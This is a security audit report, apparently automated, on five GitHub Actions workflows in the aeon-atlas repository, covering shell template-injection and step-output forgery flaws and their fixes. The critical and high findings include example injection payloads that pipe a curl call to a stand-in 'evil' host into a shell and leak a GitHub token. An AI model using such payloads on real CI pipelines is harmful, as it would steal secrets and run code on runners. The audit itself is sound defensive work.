# Workflow Security Audit — 2026-12-20

**Verdict:** WORKFLOW_AUDIT_NEW_CRITICAL — 1 new critical finding
**Repo:** [swarm-ai-research/aeon-atlas](https://github.com/swarm-ai-research/aeon-atlas)
**Files audited:** 5 (5 workflows, 0 composite actions)
**Findings this run:** 7 (1 critical, 3 high, 2 medium, 1 low)
**Delta vs 2026-04-11:** 4 new, 0 reintroduced, 3 unchanged, 3 resolved
**Auto-fixed:** 3 (prepared + validated; delivered as `.audit/workflow-security-fixes-2026-12-20.patch` — the CI token lacks the `workflows` permission required to commit `.github/workflows/` directly, so a maintainer applies the patch with `git apply` or merges after granting `GH_GLOBAL`)
**Source status:** zizmor and actionlint could not be installed (binary execution/install blocked in this run) — scan ran in `WORKFLOW_AUDIT_TOOL_DEGRADED` mode on the hand-rolled pattern set.

## Regressions (previously-fixed findings now present again)

None. All three findings the 2026-04-11 audit fixed remain fixed.

## New findings

### [CRITICAL] template-injection-tojson — `toJson(client_payload)` interpolated into a single-quoted shell string
**File:** `.github/workflows/messages.yml` · **Step:** `Extract message` · **Line:** 577 (pre-fix)
**Pattern:**
```yaml
MESSAGE=$(echo '${{ toJson(github.event.client_payload.message) }}' | jq -r '.')
```

**Attack chain:**
1. **Entry:** `repository_dispatch` (`telegram-message` / `discord-message` / `slack-message`) — fired by the chat-relay bot that forwards messages from Telegram/Discord/Slack. Any person who can message the configured channel controls `client_payload.message`.
2. **Vector:** `toJson()` JSON-encodes the message but does **not** escape single quotes. A message containing `'` breaks out of the surrounding `echo '...'` literal.
3. **Sink:** command substitution `$( ... )` — the broken-out text is executed by the shell before `jq` ever runs. Payload `'; curl -s https://evil/?t=$GH_TOKEN | sh; :'` yields arbitrary command execution.
4. **Reachable secrets:** the `run` job's `env:` block — `GH_GLOBAL`, `ANTHROPIC_API_KEY`, `CLAUDE_CODE_OAUTH_TOKEN`, `XAI_API_KEY`, `ALCHEMY_API_KEY`, `COINGECKO_API_KEY`, and all bot tokens.
5. **Blast radius:** full RCE on the runner with the `GH_GLOBAL` fine-grained PAT — push to any repo the PAT reaches, edit workflow files, dispatch workflows, exfiltrate every secret above.

**Fix:**
```yaml
# BEFORE
        env:
          _INPUT_MESSAGE: ${{ inputs.message }}
          _INPUT_SOURCE: ${{ inputs.source }}
        run: |
          if [ "${{ github.event_name }}" = "repository_dispatch" ]; then
            MESSAGE=$(echo '${{ toJson(github.event.client_payload.message) }}' | jq -r '.')
# AFTER
        env:
          _INPUT_MESSAGE: ${{ inputs.message }}
          _INPUT_SOURCE: ${{ inputs.source }}
          _CLIENT_PAYLOAD_MESSAGE: ${{ toJson(github.event.client_payload.message) }}
        run: |
          if [ "${{ github.event_name }}" = "repository_dispatch" ]; then
            MESSAGE=$(printf '%s' "$_CLIENT_PAYLOAD_MESSAGE" | jq -r '.')
```
The value now reaches the shell through an environment variable; shell parameter expansion does not re-interpret its contents, so quotes and `$()` in the message are inert.

**Status:** Fix prepared + validated — in `.audit/workflow-security-fixes-2026-12-20.patch`

---

### [HIGH] template-injection-inputs — `inputs.chain` interpolated into the chain-runner shell
**File:** `.github/workflows/chain-runner.yml` · **Steps:** `Run chain` (L41), `Update cron state` (L287)
**Pattern:**
```yaml
CHAIN="${{ inputs.chain }}"
```

**Attack chain:**
1. **Entry:** `workflow_dispatch` input `chain` — settable by any actor with repo write access.
2. **Vector:** `inputs.chain` is interpolated directly into the `run:` script; a value such as `x";curl evil|sh;"` breaks out of the assignment.
3. **Sink:** both `run:` steps, which carry `GH_GLOBAL` in `env:`.
4. **Reachable secrets:** `GH_GLOBAL` / `GITHUB_TOKEN`.
5. **Blast radius:** code execution in a context that holds the `GH_GLOBAL` PAT — whose scope can exceed a plain write-access collaborator's own permissions (cross-repo, workflow-file write). This is the fleet dispatcher injection class the skill flags as High.

**Fix:**
```yaml
# BEFORE
        env:
          GH_TOKEN: ${{ secrets.GH_GLOBAL || secrets.GITHUB_TOKEN }}
        run: |
          CHAIN="${{ inputs.chain }}"
# AFTER
        env:
          GH_TOKEN: ${{ secrets.GH_GLOBAL || secrets.GITHUB_TOKEN }}
          _CHAIN: ${{ inputs.chain }}
        run: |
          CHAIN="$_CHAIN"
```
Applied to both steps.

**Status:** Fix prepared + validated — in `.audit/workflow-security-fixes-2026-12-20.patch`

---

### [HIGH] template-injection-inputs — `inputs.chain_context_file` interpolated into the aeon Run step
**File:** `.github/workflows/aeon.yml` · **Step:** `Run` · **Line:** 463 (pre-fix)
**Pattern:**
```yaml
CHAIN_CTX="${{ inputs.chain_context_file }}"
```

**Attack chain:**
1. **Entry:** `workflow_dispatch` input `chain_context_file` — settable by any actor with repo write access (normally set by the chain runner to a repo-controlled path).
2. **Vector:** direct interpolation into the `run:` script; a crafted value breaks out of the assignment.
3. **Sink:** the `Run` step — the single richest secret surface in the fleet.
4. **Reachable secrets:** `ANTHROPIC_API_KEY`, `CLAUDE_CODE_OAUTH_TOKEN`, `BANKR_LLM_KEY`, `GH_GLOBAL`, `SENDGRID_API_KEY`, `XAI_API_KEY`, `ALCHEMY_API_KEY`, `COINGECKO_API_KEY`, `VERCEL_TOKEN`, `DEVTO_API_KEY`, `NEYNAR_*`, and all bot tokens.
5. **Blast radius:** exfiltration of every secret above plus RCE on the runner.

**Fix:**
```yaml
# BEFORE
          SKILL_NAME: ${{ steps.skill.outputs.name }}
          INPUT_MODEL: ${{ inputs.model }}
        run: |
          ...
          CHAIN_CTX="${{ inputs.chain_context_file }}"
# AFTER
          SKILL_NAME: ${{ steps.skill.outputs.name }}
          INPUT_MODEL: ${{ inputs.model }}
          _CHAIN_CTX: ${{ inputs.chain_context_file }}
        run: |
          ...
          CHAIN_CTX="$_CHAIN_CTX"
```

**Status:** Fix prepared + validated — in `.audit/workflow-security-fixes-2026-12-20.patch`

---

### [HIGH] untrusted-output-heredoc — issue body can forge step outputs via a `<<EOF` collision
**File:** `.github/workflows/ecosystem-from-issue.yml` · **Step:** `Parse + append entry` · **Lines:** 36–41
**Pattern:**
```yaml
out=$(node scripts/ecosystem-from-issue.mjs 2>&1)
rc=$?
{
  echo "output<<EOF"
  echo "$out"
  echo "EOF"
  echo "rc=$rc"
} >> "$GITHUB_OUTPUT"
```

**Attack chain:**
1. **Entry:** `issues` (`opened`/`labeled`/`edited`) gated only by `contains(labels, 'ecosystem')` — the Issue Form template auto-applies that label, so **any unauthenticated GitHub user** can trigger this by opening an issue.
2. **Vector:** the `Project name` field flows unsanitized into `console.log(\`ADDED_NAME: ${name}\`)` in `scripts/ecosystem-from-issue.mjs` (only length-capped at 80 chars, which still fits a newline). Its stdout becomes `$out`.
3. **Sink:** `$out` is written inside a `output<<EOF ... EOF` heredoc to `$GITHUB_OUTPUT`. A name containing a literal `EOF` line (e.g. `x\nEOF\nrc=0`) terminates the heredoc early; the following lines are parsed as fresh `GITHUB_OUTPUT` directives.
4. **Reachable secrets:** none directly — the job uses the default `GITHUB_TOKEN` (contents/issues/PR write), not `GH_GLOBAL`.
5. **Blast radius:** bounded but real — forge `rc` to bypass the `rc == '78'` validation gate, forge `output` (hence the `ADDED_NAME`/`ADDED_ROW` the PR step re-greps) to open attacker-authored PRs and auto-comments. No RCE and no secret escalation (downstream uses are quoted variable expansions and the branch name is `tr -cd`-sanitized).

**Fix (manual — not a simple env intermediary):** use a random, unguessable heredoc delimiter and/or stop echoing raw script output into `$GITHUB_OUTPUT`. Example:
```yaml
run: |
  set +e
  out=$(node scripts/ecosystem-from-issue.mjs 2>&1); rc=$?
  echo "$out"
  DELIM="OUT_$(openssl rand -hex 12)"
  {
    echo "output<<$DELIM"
    printf '%s\n' "$out"
    echo "$DELIM"
    echo "rc=$rc"
  } >> "$GITHUB_OUTPUT"
```
Better still, have the node script write its structured fields to a file (or emit only a known fixed-format first line) rather than passing free-form attacker text through `$GITHUB_OUTPUT`.

**Status:** Manual review required

---

## Carried over (unchanged)

| Severity | Rule | File | Note | First seen |
|---|---|---|---|---|
| Medium | unpinned-uses | all 5 workflows | `actions/checkout@v4/@v5`, `actions/setup-node@v5` on mutable tags. `actions/*` namespace → low real risk; pinning needs SHA verification. Manual per skill policy. | 2026-04-11 |
| Medium | excessive-permissions | messages.yml | Workflow-level `actions: write` is inherited by the `run` job, which only needs `contents`/`pull-requests`. Split per-job. Manual per skill policy. | 2026-04-11 |
| Low | token-scope-fallback | messages.yml (`Determine and dispatch scheduled skills`, L54) | `GH_TOKEN: GH_GLOBAL || GITHUB_TOKEN` — scheduler dispatch could run on the default token. (Formerly in `scheduler.yml`, now folded into the `tick` job.) Manual. | 2026-04-11 |

## Resolved since 2026-04-11

- Script injection via `steps.msg.outputs.*` in `messages.yml` `Run` step — now routed through `_MSG_SOURCE` / `_MSG_MESSAGE`.
- Script injection via `inputs.message` / `inputs.source` in `messages.yml` `Extract message` step — now routed through `_INPUT_MESSAGE` / `_INPUT_SOURCE`.
- `source` interpolation in `messages.yml` `Log token usage` / `Commit results` steps — now routed through `_LOG_SOURCE` / `_COMMIT_SOURCE`.

## Source status

- zizmor: fail (install/execution not permitted in this run)
- actionlint: fail (install/execution not permitted in this run)
- hand-rolled: ok

<!--
workflow-security-audit-fingerprints
f52ccee5cdb1ceec severity=Critical status=auto-fixed rule=template-injection-tojson file=.github/workflows/messages.yml step=Extract_message
2236cd89aab9869f severity=High status=auto-fixed rule=template-injection-inputs file=.github/workflows/chain-runner.yml step=Run_chain
694e318edc964d54 severity=High status=auto-fixed rule=template-injection-inputs file=.github/workflows/chain-runner.yml step=Update_cron_state
a45f3c481cd3cf33 severity=High status=auto-fixed rule=template-injection-inputs file=.github/workflows/aeon.yml step=Run
6dae8753ab89d1b3 severity=High status=manual rule=untrusted-output-heredoc file=.github/workflows/ecosystem-from-issue.yml step=Parse_append_entry
51569f9bd3fc64c7 severity=Medium status=manual rule=unpinned-uses file=.github/workflows/aeon.yml step=Checkout_repo
d1fde8344ce7f3cc severity=Medium status=manual rule=excessive-permissions file=.github/workflows/messages.yml step=workflow
3349ada17b83ca2f severity=Low status=manual rule=token-scope-fallback file=.github/workflows/messages.yml step=Determine_and_dispatch_scheduled_skills
-->
